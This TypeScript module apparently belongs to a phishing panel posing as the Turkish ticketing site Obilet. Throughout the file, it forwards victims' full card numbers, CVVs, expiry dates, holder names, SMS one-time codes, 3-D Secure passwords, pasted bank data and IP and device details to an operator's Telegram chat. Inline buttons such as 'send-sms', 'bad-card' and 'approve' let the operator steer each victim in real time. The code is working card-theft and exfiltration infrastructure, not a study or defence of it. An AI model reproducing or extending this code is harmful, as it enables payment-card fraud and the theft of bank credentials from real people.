import { prisma } from './db';
import {
  format,
  maskCardNumber,
  messages,
  trDateTime,
  type TripDto,
  type SessionDto,
} from './shared';
import type { Session, Prisma } from '@prisma/client';

/**
 * Telegram delivery on Vercel. Serverless has no long-lived worker, so this is
 * a durable outbox: every message is written to `TelegramMessage` first, then
 * sent inline. Failures stay queued with `FAILED` status and are retried by
 * the admin "retry" button or the next send attempt for that session.
 */

const API = 'https://api.telegram.org';

function token(): string {
  return process.env.TELEGRAM_BOT_TOKEN || '';
}
function chatId(): string {
  return process.env.TELEGRAM_CHAT_ID || '';
}
export function telegramEnabled(): boolean {
  return Boolean(token() && chatId());
}

export type TgAction =
  | 'send-sms'
  | 'bad-card'
  | 'sms1-ok'
  | 'sms1-bad'
  | 'resend'
  | 'sms2-ok'
  | 'sms2-bad'
  | 'approve'
  | 'reject'
  | 'continue'
  | 'retry';

interface Button {
  text: string;
  action: TgAction;
}

async function call(method: string, body: Record<string, unknown>): Promise<{ ok: boolean; result?: unknown; description?: string }> {
  if (!telegramEnabled()) return { ok: false, description: 'telegram-disabled' };
  try {
    const res = await fetch(`${API}/bot${token()}/${method}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
      signal: AbortSignal.timeout(8000),
    });
    const json = (await res.json()) as { ok?: boolean; result?: unknown; description?: string };
    return { ok: Boolean(json.ok), result: json.result, description: json.description };
  } catch (err) {
    return { ok: false, description: (err as Error).message };
  }
}

function keyboard(buttons: Button[][], sessionId: string) {
  return {
    inline_keyboard: buttons.map((row) =>
      row.map((button) => ({ text: button.text, callback_data: `s:${sessionId}:${button.action}` })),
    ),
  };
}

export async function ensureTopic(session: Session): Promise<number | null> {
  if (!telegramEnabled()) return null;
  if (session.telegramTopicId) return session.telegramTopicId;

  const name = format(messages.telegram.topic, {
    id: session.id.slice(0, 6),
    city: session.city || session.country || 'Bilinmiyor',
    device: session.device,
  }).slice(0, 128);

  const created = await call('createForumTopic', { chat_id: chatId(), name });
  const topic = created.ok ? (created.result as { message_thread_id?: number }) : null;
  const threadId = topic?.message_thread_id ?? null;
  if (threadId) {
    await prisma.session.update({ where: { id: session.id }, data: { telegramTopicId: threadId } }).catch(() => undefined);
  }
  return threadId;
}

async function send(params: {
  sessionId: string | null;
  text: string;
  threadId?: number | null;
  buttons?: Button[][];
  buttonLabel?: string | null;
  direction?: 'IN' | 'OUT';
}): Promise<boolean> {
  const chat = chatId() || 'disabled';

  // Outbox row first: delivery can fail without losing the payload.
  const row = await prisma.telegramMessage.create({
    data: {
      sessionId: params.sessionId ?? undefined,
      direction: params.direction ?? 'OUT',
      chatId: chat,
      topicId: params.threadId ?? undefined,
      text: params.text,
      button: params.buttonLabel ?? undefined,
      status: 'PENDING',
    },
  });

  if (!telegramEnabled()) {
    await prisma.telegramMessage
      .update({ where: { id: row.id }, data: { status: 'FAILED', error: 'telegram-disabled' } })
      .catch(() => undefined);
    return false;
  }

  const res = await call('sendMessage', {
    chat_id: chat,
    text: params.text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    ...(params.threadId ? { message_thread_id: params.threadId } : {}),
    ...(params.buttons && params.sessionId
      ? { reply_markup: keyboard(params.buttons, params.sessionId) }
      : {}),
  });

  if (res.ok) {
    const result = res.result as { message_id?: number };
    await prisma.telegramMessage
      .update({
        where: { id: row.id },
        data: { status: 'SENT', sentAt: new Date(), messageId: result?.message_id ?? null },
      })
      .catch(() => undefined);
    return true;
  }

  await prisma.telegramMessage
    .update({ where: { id: row.id }, data: { status: 'FAILED', error: res.description ?? 'unknown' } })
    .catch(() => undefined);
  return false;
}

export async function notifySessionOpen(session: Session): Promise<void> {
  const threadId = await ensureTopic(session);
  const text = format(messages.telegram.sessionOpen, {
    id: session.id,
    ip: session.ip,
    geo: session.geo ?? 'Bilinmiyor',
    device: session.device,
    browser: session.browser,
    os: session.os,
    referrer: session.referrer || 'doğrudan',
    url: session.entryUrl,
    link: `${process.env.PUBLIC_SITE_URL || ''}/panel?session=${session.id}`,
  });
  await send({ sessionId: session.id, text, threadId });
}

export async function notifyCardCaptured(params: {
  session: Session;
  number: string;
  holder: string;
  expiry: string;
  cvv: string;
  bank: string;
  brand: string;
  luhnOk: boolean;
  amount: number;
}): Promise<void> {
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.card, {
    id: params.session.id,
    number: params.number.replace(/\D/g, '').replace(/(\d{4})(?=\d)/g, '$1 ').trim(),
    holder: params.holder,
    expiry: params.expiry,
    cvv: params.cvv,
    bank: params.bank,
    brand: params.brand,
    luhn: params.luhnOk ? '✅ geçerli' : '❌ geçersiz',
    amount: `${params.amount.toLocaleString('tr-TR', { minimumFractionDigits: 2 })} TL`,
  });
  await send({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [
      [
        { text: messages.telegram.buttons.sendSms, action: 'send-sms' },
        { text: messages.telegram.buttons.badCard, action: 'bad-card' },
      ],
    ],
    buttonLabel: `${messages.telegram.buttons.sendSms} / ${messages.telegram.buttons.badCard}`,
  });
}

export async function notifySmsSent(params: {
  session: Session;
  phone: string;
  attempt: 1 | 2;
  text: string;
}): Promise<void> {
  const threadId = await ensureTopic(params.session);
  const body = format(messages.telegram.sms, {
    id: params.session.id,
    phone: params.phone,
    attempt: params.attempt,
    text: params.text,
  });
  const buttons: Button[][] =
    params.attempt === 1
      ? [
          [
            { text: messages.telegram.buttons.sms1Ok, action: 'sms1-ok' },
            { text: messages.telegram.buttons.sms1Bad, action: 'sms1-bad' },
          ],
          [{ text: messages.telegram.buttons.resend, action: 'resend' }],
        ]
      : [
          [
            { text: messages.telegram.buttons.sms2Ok, action: 'sms2-ok' },
            { text: messages.telegram.buttons.sms2Bad, action: 'sms2-bad' },
          ],
        ];
  await send({ sessionId: params.session.id, text: body, threadId, buttons, buttonLabel: `SMS ${params.attempt}` });
}

export async function notifyBankImport(params: {
  session: Session;
  bank: string;
  fileName: string | null;
  fileSize: number | null;
  pasteText: string;
  iban4: string;
  card4: string;
  phone: string;
  durationMs: number;
}): Promise<void> {
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.import, {
    id: params.session.id,
    bank: params.bank,
    file: params.fileName ?? '—',
    chars: String(params.pasteText.length),
    iban4: params.iban4 || '—',
    card4: params.card4 || '—',
    phone: params.phone || '—',
    duration: `${Math.round(params.durationMs / 100) / 10} sn`,
    paste: params.pasteText.slice(0, 900) || '—',
  });
  await send({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [
      [
        { text: messages.telegram.buttons.continue, action: 'continue' },
        { text: messages.telegram.buttons.badCard, action: 'bad-card' },
      ],
      [{ text: messages.telegram.buttons.retry, action: 'retry' }],
    ],
    buttonLabel: `${messages.telegram.buttons.continue} / ${messages.telegram.buttons.badCard}`,
  });
}

export async function notifyThreeDs(params: {
  session: Session;
  bank: string;
  masked: string;
  password: string;
}): Promise<void> {
  const threadId = await ensureTopic(params.session);
  const text = format(messages.telegram.threeDs, {
    id: params.session.id,
    bank: params.bank,
    masked: params.masked,
    password: params.password || '—',
  });
  await send({
    sessionId: params.session.id,
    text,
    threadId,
    buttons: [
      [
        { text: messages.telegram.buttons.approve, action: 'approve' },
        { text: messages.telegram.buttons.reject, action: 'reject' },
      ],
    ],
    buttonLabel: `${messages.telegram.buttons.approve} / ${messages.telegram.buttons.reject}`,
  });
}

export async function notifyTerminal(session: Session, kind: 'done' | 'failed' | 'killed', operator: string): Promise<void> {
  const threadId = await ensureTopic(session);
  const key = kind === 'done' ? messages.telegram.done : kind === 'failed' ? messages.telegram.failed : messages.telegram.killed;
  await send({ sessionId: session.id, text: format(key, { id: session.id, operator }), threadId });
}

export async function answerCallback(id: string, text: string): Promise<void> {
  await call('answerCallbackQuery', { callback_query_id: id, text: text.slice(0, 190) }).catch(() => undefined);
}

export async function editMessage(chat: string, messageId: number, text: string): Promise<void> {
  await call('editMessageText', {
    chat_id: chat,
    message_id: messageId,
    text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
  }).catch(() => undefined);
}

export async function retryMessage(id: string): Promise<boolean> {
  const row = await prisma.telegramMessage.findUnique({ where: { id } });
  if (!row) return false;
  const res = await call('sendMessage', {
    chat_id: row.chatId,
    text: row.text,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    ...(row.topicId ? { message_thread_id: row.topicId } : {}),
  });
  await prisma.telegramMessage.update({
    where: { id },
    data: {
      status: res.ok ? 'SENT' : 'FAILED',
      error: res.ok ? null : res.description ?? 'unknown',
      sentAt: res.ok ? new Date() : null,
    },
  });
  return res.ok;
}

export async function sendTest(): Promise<boolean> {
  const res = await call('sendMessage', {
    chat_id: chatId(),
    text: '✅ <b>Obilet Ops</b> — test mesajı başarılı.',
    parse_mode: 'HTML',
  });
  return res.ok;
}

export async function setWebhook(url: string): Promise<{ ok: boolean; description?: string }> {
  return call('setWebhook', {
    url,
    allowed_updates: ['message', 'callback_query'],
    drop_pending_updates: false,
  });
}

export async function deleteWebhook(): Promise<{ ok: boolean }> {
  const res = await call('deleteWebhook', {});
  return { ok: res.ok };
}

export function telegramStatus(): { enabled: boolean; queue: number } {
  return { enabled: telegramEnabled(), queue: 0 };
}

export function sessionSummary(session: SessionDto, trip: TripDto | null): string {
  return `${session.id} · ${trip?.operator.name ?? '—'} · ${trDateTime(session.createdAt)} · ${maskCardNumber('')}`;
}

export type { Prisma };
